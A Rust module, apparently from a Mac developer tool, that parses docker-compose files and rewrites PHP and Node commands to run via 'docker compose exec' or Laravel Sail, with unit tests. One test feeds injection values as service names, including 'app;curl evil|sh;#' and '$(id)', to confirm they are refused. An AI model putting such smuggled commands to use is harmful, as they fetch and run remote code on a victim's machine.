//! Where a project's commands run: on this Mac, or in the container the
//! project lives in.
//!
//! Read from the compose file (never run): the service that mounts the
//! project folder (`./:/var/www`) is the app container, a `node` service
//! that mounts it runs npm & Co. Laravel Sail (`vendor/bin/sail` and a
//! `laravel.test` service) runs through `./vendor/bin/sail`. Commands are
//! rewritten when they run: `php artisan migrate` →
//! `docker compose exec app php artisan migrate`.

use crate::value::V;

/// A service that has the project folder mounted.
#[derive(Debug, Clone, PartialEq)]
pub struct Service {
    pub name: String,
    /// Where the project folder is inside the container (`/var/www`).
    pub dir: String,
    /// The image, or "build …" (for picking the PHP or Node service).
    pub image: String,
    /// The service's own `working_dir` (no `-w` needed when it is `dir`).
    pub working_dir: Option<String>,
}

/// The containers a project could run its commands in.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Containers {
    /// Services mounting the project folder, in file order.
    pub services: Vec<Service>,
    /// Laravel Sail is installed and configured.
    pub sail: bool,
    /// The compose file's name (for the panel).
    pub file: String,
}

/// What kind of command a script is (decides the container).
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum Tool {
    /// `php`, `composer`, artisan: the app container.
    Php,
    /// npm, pnpm, yarn, bun, npx: a Node container if there is one.
    Node,
    /// Everything else (make, docker compose itself …): on the Mac.
    Local,
}

/// Where commands run, as chosen (settings) or detected.
#[derive(Debug, Clone, PartialEq)]
pub enum Target {
    Local,
    Sail,
    /// `docker compose exec <service>`: PHP commands in `php`, Node
    /// commands in `node`; a part that is `None` stays on the Mac (never
    /// both: that is [`Target::Local`]).
    Compose {
        php: Option<Service>,
        node: Option<Service>,
    },
}

/// Paths in a compose `volumes:` entry that mean "the project folder".
fn is_project_source(src: &str) -> bool {
    matches!(
        src.trim_end_matches('/'),
        "." | "" | "${PWD}" | "$PWD" | "${PWD:-.}"
    ) && !src.is_empty()
}

/// The container path the project folder is mounted at, from one
/// `volumes:` entry (short `./:/var/www:cached` or long syntax).
fn mount_target(v: &V) -> Option<String> {
    let (src, dst) = match v.str() {
        Some(s) => {
            let mut parts = s.splitn(3, ':');
            (parts.next()?.to_string(), parts.next()?.to_string())
        }
        None => (
            v.get_str("source")?.to_string(),
            v.get_str("target")?.to_string(),
        ),
    };
    if !is_project_source(&src) || !dst.starts_with('/') {
        return None;
    }
    let d = dst.trim_end_matches('/');
    Some(if d.is_empty() { "/".into() } else { d.into() })
}

/// The services of a compose file that mount the project folder.
pub fn read_compose(doc: &V, file: &str, sail_installed: bool) -> Containers {
    let mut services = Vec::new();
    let mut has_sail_service = false;
    for (name, svc) in doc.get("services").and_then(V::map).unwrap_or(&[]) {
        if name == "laravel.test" {
            has_sail_service = true;
        }
        // The name is typed into the terminal: only what Compose itself
        // allows ([a-zA-Z0-9][a-zA-Z0-9_.-]*), never shell syntax.
        if !is_service_name(name) {
            continue;
        }
        let dir = svc
            .get("volumes")
            .and_then(V::list)
            .unwrap_or(&[])
            .iter()
            .find_map(mount_target);
        let Some(dir) = dir else { continue };
        let image = match (svc.get_str("image"), svc.get("build")) {
            (Some(i), _) => i.to_string(),
            (None, Some(b)) => format!(
                "build {}",
                b.str()
                    .or_else(|| b.get_str("dockerfile"))
                    .or_else(|| b.get_str("context"))
                    .unwrap_or_default()
            ),
            (None, None) => String::new(),
        };
        services.push(Service {
            name: name.clone(),
            dir,
            image,
            working_dir: svc
                .get_str("working_dir")
                .map(|w| w.trim_end_matches('/').to_string()),
        });
    }
    Containers {
        services,
        sail: sail_installed && has_sail_service,
        file: file.to_string(),
    }
}

/// A valid Compose service name (`^[a-zA-Z0-9][a-zA-Z0-9_.-]*$`).
pub fn is_service_name(name: &str) -> bool {
    let mut chars = name.chars();
    chars.next().is_some_and(|c| c.is_ascii_alphanumeric())
        && chars.all(|c| c.is_ascii_alphanumeric() || "_.-".contains(c))
}

/// Services that only serve files or data; commands never run there.
fn is_infra(s: &Service) -> bool {
    let i = s.image.to_lowercase();
    [
        "nginx", "caddy", "httpd", "apache", "traefik", "mysql", "mariadb", "postgres", "redis",
    ]
    .iter()
    .any(|x| i.contains(x))
}

fn is_node(s: &Service) -> bool {
    let i = s.image.to_lowercase();
    s.name == "node" || i.starts_with("node:") || i.starts_with("node@") || i.contains("/node:")
}

impl Containers {
    /// The service PHP commands run in: a PHP image, else a service that
    /// isn't Node or a web server (`app`, `php`, `laravel`, `workspace`
    /// first).
    pub fn php_service(&self) -> Option<&Service> {
        let cands: Vec<&Service> = self
            .services
            .iter()
            .filter(|s| !is_infra(s) && !is_node(s))
            .collect();
        let named = |names: &[&str]| {
            cands
                .iter()
                .copied()
                .find(|s| names.contains(&s.name.as_str()))
        };
        cands
            .iter()
            .copied()
            .find(|s| s.image.to_lowercase().contains("php"))
            .or_else(|| named(&["app", "php", "laravel", "workspace", "web", "backend"]))
            .or_else(|| cands.first().copied())
    }

    pub fn node_service(&self) -> Option<&Service> {
        self.services.iter().find(|s| is_node(s))
    }

    pub fn service(&self, name: &str) -> Option<&Service> {
        self.services.iter().find(|s| s.name == name)
    }

    /// Services commands can run in: not web servers or databases.
    pub fn runnable(&self) -> impl Iterator<Item = &Service> {
        self.services.iter().filter(|s| !is_infra(s))
    }

    /// Where commands run without a choice in the settings.
    pub fn auto(&self) -> Target {
        self.target(None, None)
    }

    /// The target for the saved choices of the main (PHP) and the Node
    /// container: "local", "auto" (or none), or a service name (an
    /// unknown one counts as "auto").
    pub fn target(&self, main: Option<&str>, node: Option<&str>) -> Target {
        let pick = |choice: Option<&str>, auto: Option<&Service>| -> Option<Service> {
            match choice {
                Some("local") => None,
                Some(name) if !name.is_empty() && name != "auto" => {
                    self.service(name).or(auto).cloned()
                }
                _ => auto.cloned(),
            }
        };
        let main_auto = matches!(main, None | Some("") | Some("auto"));
        if self.sail && main_auto && matches!(node, None | Some("") | Some("auto")) {
            return Target::Sail;
        }
        let php = pick(main, self.php_service());
        let node = pick(node, self.node_service());
        if php.is_none() && node.is_none() {
            Target::Local
        } else {
            Target::Compose { php, node }
        }
    }
}

/// The kind of command a shell line starts with.
pub fn tool_of(command: &str) -> Tool {
    match command.split_whitespace().next().unwrap_or("") {
        "php"
        | "composer"
        | "./vendor/bin/phpunit"
        | "vendor/bin/phpunit"
        | "./vendor/bin/pest"
        | "vendor/bin/pest"
        | "./vendor/bin/pint"
        | "vendor/bin/pint" => Tool::Php,
        "npm" | "pnpm" | "yarn" | "bun" | "npx" | "pnpx" | "bunx" => Tool::Node,
        _ => Tool::Local,
    }
}

/// Quote for `sh -c '…'` and paths.
fn sq(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\"'\"'"))
}

/// Needs a shell to run (`&&`, pipes, variables, quotes …).
fn needs_shell(command: &str) -> bool {
    command.contains([
        '&', '|', ';', '>', '<', '$', '`', '(', ')', '*', '"', '\'', '\\', '~', '#', '{', '}', '!',
        '?', '[', ']', '\n',
    ])
}

/// `docker compose exec` in `svc`, in the project folder.
fn exec_in(svc: &Service, command: &str) -> String {
    let w = if svc.working_dir.as_deref() == Some(svc.dir.as_str()) {
        String::new()
    } else {
        format!(" -w {}", sq(&svc.dir))
    };
    if needs_shell(command) {
        format!("docker compose exec{w} {} sh -c {}", svc.name, sq(command))
    } else {
        format!("docker compose exec{w} {} {command}", svc.name)
    }
}

/// `command` as it runs on `target` (unchanged when it stays on the Mac).
pub fn wrap(command: &str, target: &Target) -> String {
    let tool = tool_of(command);
    if tool == Tool::Local {
        return command.to_string();
    }
    match target {
        Target::Local => command.to_string(),
        // Sail's own shortcuts: `sail artisan`, `sail composer`, `sail npm` …
        Target::Sail if needs_shell(command) => {
            format!("./vendor/bin/sail exec laravel.test sh -c {}", sq(command))
        }
        Target::Sail => match command.strip_prefix("php artisan") {
            Some(rest) => format!("./vendor/bin/sail artisan{rest}"),
            None => format!("./vendor/bin/sail {command}"),
        },
        Target::Compose { php, node } => match (tool, php, node) {
            (Tool::Php, Some(p), _) => exec_in(p, command),
            (Tool::Node, _, Some(n)) => exec_in(n, command),
            _ => command.to_string(),
        },
    }
}

/// The command that starts the containers.
pub fn up_command(target: &Target) -> Option<&'static str> {
    match target {
        Target::Local => None,
        Target::Sail => Some("./vendor/bin/sail up -d"),
        Target::Compose { .. } => Some("docker compose up -d"),
    }
}

/// The services `target` runs commands in (for the running check).
pub fn target_services(target: &Target) -> Vec<String> {
    match target {
        Target::Local => Vec::new(),
        Target::Sail => vec!["laravel.test".into()],
        Target::Compose { php, node } => {
            let mut v: Vec<String> = php.iter().chain(node).map(|s| s.name.clone()).collect();
            v.dedup();
            v
        }
    }
}

/// The running services from `docker compose ps --format json` (one JSON
/// object per line, or an array in older versions).
pub fn running_services(ps_json: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut take = |v: &serde_json::Value| {
        let state = v.get("State").and_then(|s| s.as_str()).unwrap_or("");
        if state.eq_ignore_ascii_case("running") {
            if let Some(s) = v.get("Service").and_then(|s| s.as_str()) {
                out.push(s.to_string());
            }
        }
    };
    let t = ps_json.trim();
    if t.starts_with('[') {
        if let Ok(serde_json::Value::Array(items)) = serde_json::from_str(t) {
            items.iter().for_each(&mut take);
        }
    } else {
        for line in t.lines() {
            if let Ok(v) = serde_json::from_str::<serde_json::Value>(line) {
                take(&v);
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::value;

    const KLARO: &str = r#"
services:
  app:
    build:
      context: .
      dockerfile: docker/php/Dockerfile
    working_dir: /var/www
    volumes:
      - ./:/var/www:cached
      - ./docker/php/local.ini:/usr/local/etc/php/conf.d/local.ini
  nginx:
    image: nginx:1.31.9-alpine
    volumes:
      - ./:/var/www:cached
  db:
    image: mysql:8.4
  node:
    image: node:22-alpine
    working_dir: /var/www
    volumes:
      - ./:/var/www
  queue:
    build: .
    volumes:
      - ./:/var/www:cached
"#;

    fn klaro() -> Containers {
        read_compose(&value::yaml(KLARO).unwrap(), "docker-compose.yml", false)
    }

    #[test]
    fn finds_the_php_and_node_services() {
        let c = klaro();
        let names: Vec<&str> = c.services.iter().map(|s| s.name.as_str()).collect();
        assert_eq!(names, ["app", "nginx", "node", "queue"]);
        assert_eq!(c.php_service().unwrap().name, "app");
        assert_eq!(c.php_service().unwrap().dir, "/var/www");
        assert_eq!(c.node_service().unwrap().name, "node");
        assert!(!c.sail);
    }

    #[test]
    fn commands_go_to_the_right_container() {
        let c = klaro();
        let t = c.auto();
        assert_eq!(
            wrap("php artisan migrate", &t),
            "docker compose exec app php artisan migrate"
        );
        assert_eq!(
            wrap("composer test", &t),
            "docker compose exec app composer test"
        );
        assert_eq!(
            wrap("pnpm run dev", &t),
            "docker compose exec node pnpm run dev"
        );
        assert_eq!(wrap("make test", &t), "make test");
        assert_eq!(wrap("docker compose up -d", &t), "docker compose up -d");
        assert_eq!(
            wrap("composer install && php artisan key:generate", &t),
            "docker compose exec app sh -c 'composer install && php artisan key:generate'"
        );
        assert_eq!(
            wrap("php artisan serve", &Target::Local),
            "php artisan serve"
        );
        assert_eq!(
            wrap("php artisan queue:work", &c.target(Some("queue"), None)),
            "docker compose exec -w '/var/www' queue php artisan queue:work"
        );
        // PHP on this Mac, npm still in the node container.
        let t = c.target(Some("local"), None);
        assert_eq!(wrap("php artisan about", &t), "php artisan about");
        assert_eq!(
            wrap("npm run dev", &t),
            "docker compose exec node npm run dev"
        );
        assert_eq!(c.target(Some("local"), Some("local")), Target::Local);
        // npm in the app container.
        assert_eq!(
            wrap("npm ci", &c.target(None, Some("app"))),
            "docker compose exec app npm ci"
        );
        assert_eq!(c.target(Some("gone"), None), c.auto());
        let names: Vec<&str> = c.runnable().map(|s| s.name.as_str()).collect();
        assert_eq!(names, ["app", "node", "queue"], "no web server");
        assert_eq!(target_services(&c.auto()), ["app", "node"]);
    }

    #[test]
    fn long_syntax_and_no_working_dir() {
        let doc = value::yaml(
            "services:\n  php:\n    image: php:8.4-cli\n    volumes:\n      - type: bind\n        source: .\n        target: /app\n",
        )
        .unwrap();
        let c = read_compose(&doc, "compose.yaml", false);
        assert_eq!(
            wrap("php artisan about", &c.auto()),
            "docker compose exec -w '/app' php php artisan about"
        );
        // npm stays on the Mac without a Node container.
        assert_eq!(wrap("npm run build", &c.auto()), "npm run build");
    }

    #[test]
    fn sail() {
        let doc = value::yaml(
            "services:\n  laravel.test:\n    image: sail-8.4/app\n    volumes:\n      - '.:/var/www/html'\n",
        )
        .unwrap();
        let c = read_compose(&doc, "docker-compose.yml", true);
        assert!(c.sail);
        let t = c.auto();
        assert_eq!(t, Target::Sail);
        assert_eq!(
            wrap("php artisan migrate", &t),
            "./vendor/bin/sail artisan migrate"
        );
        assert_eq!(
            wrap("composer install", &t),
            "./vendor/bin/sail composer install"
        );
        assert_eq!(wrap("npm run dev", &t), "./vendor/bin/sail npm run dev");
        assert_eq!(
            wrap("./vendor/bin/sail up -d", &t),
            "./vendor/bin/sail up -d"
        );
        assert_eq!(
            wrap("composer i && npm ci", &t),
            "./vendor/bin/sail exec laravel.test sh -c 'composer i && npm ci'"
        );
        assert_eq!(up_command(&t), Some("./vendor/bin/sail up -d"));
        // Without vendor/bin/sail it is a plain compose project.
        let c = read_compose(&doc, "docker-compose.yml", false);
        assert!(matches!(c.auto(), Target::Compose { .. }));
    }

    #[test]
    fn a_project_without_a_mounted_folder_stays_local() {
        // Only a file is mounted (like a packaged Java service).
        let doc = value::yaml(
            "services:\n  app:\n    build: .\n    volumes:\n      - ./apiusers.properties:/opt/app/apiusers.properties:ro\n",
        )
        .unwrap();
        let c = read_compose(&doc, "docker-compose.yml", false);
        assert!(c.services.is_empty());
        assert_eq!(c.auto(), Target::Local);
        assert_eq!(up_command(&c.auto()), None);
    }

    #[test]
    fn shell_syntax_in_service_names_is_refused() {
        let doc = value::yaml(
            "services:\n  \"app;curl evil|sh;#\":\n    build: .\n    volumes:\n      - ./:/var/www\n  \"$(id)\":\n    build: .\n    volumes:\n      - ./:/var/www\n",
        )
        .unwrap();
        let c = read_compose(&doc, "docker-compose.yml", false);
        assert!(c.services.is_empty(), "{:?}", c.services);
        assert_eq!(c.auto(), Target::Local);
        assert!(
            is_service_name("app") && is_service_name("laravel.test") && is_service_name("db_1")
        );
        assert!(!is_service_name("-x") && !is_service_name("a b") && !is_service_name(""));
    }

    #[test]
    fn running_services_from_docker() {
        let lines =
            "{\"Service\":\"app\",\"State\":\"running\"}\n{\"Service\":\"db\",\"State\":\"exited\"}\n";
        assert_eq!(running_services(lines), ["app"]);
        assert_eq!(
            running_services(r#"[{"Service":"node","State":"running"}]"#),
            ["node"]
        );
        assert!(running_services("").is_empty());
    }
}
